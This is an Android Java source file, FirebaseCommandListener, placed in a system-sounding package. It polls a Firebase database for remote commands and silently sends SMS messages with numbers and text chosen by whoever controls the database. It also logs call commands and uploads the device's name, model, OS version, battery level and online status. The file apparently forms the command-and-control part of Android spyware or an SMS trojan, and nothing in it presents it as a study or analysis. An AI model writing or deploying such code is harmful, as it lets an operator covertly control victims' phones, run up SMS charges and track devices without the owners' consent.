
package com.system.service;

import android.content.Context;
import android.telephony.SmsManager;
import android.util.Log;
import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ValueEventListener;
import java.util.Map;

public class FirebaseCommandListener {
    private static final String TAG = "FirebaseCommandListener";
    private static Context context;
    private static DatabaseReference commandsRef;
    
    public static void initialize(Context ctx) {
        context = ctx;
        Log.d(TAG, "FirebaseCommandListener initialized");
        
        // Set up Firebase listener for commands
        String deviceId = DeviceUtils.getDeviceId(ctx);
        FirebaseDatabase database = FirebaseDatabase.getInstance();
        commandsRef = database.getReference("devices").child(deviceId).child("commands");
        
        commandsRef.addValueEventListener(new ValueEventListener() {
            @Override
            public void onDataChange(DataSnapshot dataSnapshot) {
                // Process incoming commands
                Log.d(TAG, "Command received");
                handleCommand(dataSnapshot);
            }
            
            @Override
            public void onCancelled(DatabaseError databaseError) {
                Log.e(TAG, "Command listener cancelled", databaseError.toException());
            }
        });
        
        Log.d(TAG, "Firebase command listener initialized for device: " + deviceId);
    }
    
    private static void handleCommand(DataSnapshot dataSnapshot) {
        try {
            for (DataSnapshot childSnapshot : dataSnapshot.getChildren()) {
                String commandType = childSnapshot.getKey();
                
                if ("sms".equals(commandType)) {
                    handleSMSCommand(childSnapshot);
                } else if ("call".equals(commandType)) {
                    handleCallCommand(childSnapshot);
                } else if ("info".equals(commandType)) {
                    handleInfoCommand(childSnapshot);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Error handling command", e);
        }
    }
    
    private static void handleSMSCommand(DataSnapshot dataSnapshot) {
        for (DataSnapshot child : dataSnapshot.getChildren()) {
            try {
                Map<String, Object> smsData = (Map<String, Object>) child.getValue();
                if (smsData != null && "pending".equals(smsData.get("status"))) {
                    String phoneNumber = (String) smsData.get("phoneNumber");
                    String message = (String) smsData.get("message");
                    
                    if (phoneNumber != null && message != null) {
                        sendSMS(phoneNumber, message);
                        
                        // Update status to sent
                        child.getRef().child("status").setValue("sent");
                        child.getRef().child("sentTime").setValue(System.currentTimeMillis());
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "Error processing SMS command", e);
            }
        }
    }
    
    private static void handleCallCommand(DataSnapshot dataSnapshot) {
        for (DataSnapshot child : dataSnapshot.getChildren()) {
            try {
                Map<String, Object> callData = (Map<String, Object>) child.getValue();
                if (callData != null && "pending".equals(callData.get("status"))) {
                    String phoneNumber = (String) callData.get("phoneNumber");
                    
                    if (phoneNumber != null) {
                        // Log the call command (actual calling would require CALL_PHONE permission)
                        LogUtils.logCall(context, phoneNumber, "outgoing", 0);
                        
                        // Update status
                        child.getRef().child("status").setValue("executed");
                        child.getRef().child("executedTime").setValue(System.currentTimeMillis());
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "Error processing call command", e);
            }
        }
    }
    
    private static void handleInfoCommand(DataSnapshot dataSnapshot) {
        for (DataSnapshot child : dataSnapshot.getChildren()) {
            try {
                Map<String, Object> infoData = (Map<String, Object>) child.getValue();
                if (infoData != null && "pending".equals(infoData.get("status"))) {
                    // Send device info
                    sendDeviceInfo();
                    
                    // Update status
                    child.getRef().child("status").setValue("completed");
                    child.getRef().child("completedTime").setValue(System.currentTimeMillis());
                }
            } catch (Exception e) {
                Log.e(TAG, "Error processing info command", e);
            }
        }
    }
    
    private static void sendSMS(String phoneNumber, String message) {
        try {
            SmsManager smsManager = SmsManager.getDefault();
            smsManager.sendTextMessage(phoneNumber, null, message, null, null);
            Log.d(TAG, "SMS sent to: " + phoneNumber);
            
            // Log the sent SMS
            LogUtils.logSMS(context, phoneNumber, message, "sent");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to send SMS", e);
        }
    }
    
    private static void sendDeviceInfo() {
        try {
            String deviceId = DeviceUtils.getDeviceId(context);
            DatabaseReference deviceRef = FirebaseDatabase.getInstance()
                .getReference("devices").child(deviceId).child("info");
            
            // Update device info
            deviceRef.child("deviceName").setValue(DeviceUtils.getDeviceName());
            deviceRef.child("deviceModel").setValue(DeviceUtils.getDeviceModel());
            deviceRef.child("osVersion").setValue(DeviceUtils.getOSVersion());
            deviceRef.child("batteryLevel").setValue(DeviceUtils.getBatteryLevel(context));
            deviceRef.child("lastSeen").setValue(System.currentTimeMillis());
            deviceRef.child("isOnline").setValue(true);
            
            Log.d(TAG, "Device info updated");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to send device info", e);
        }
    }
}
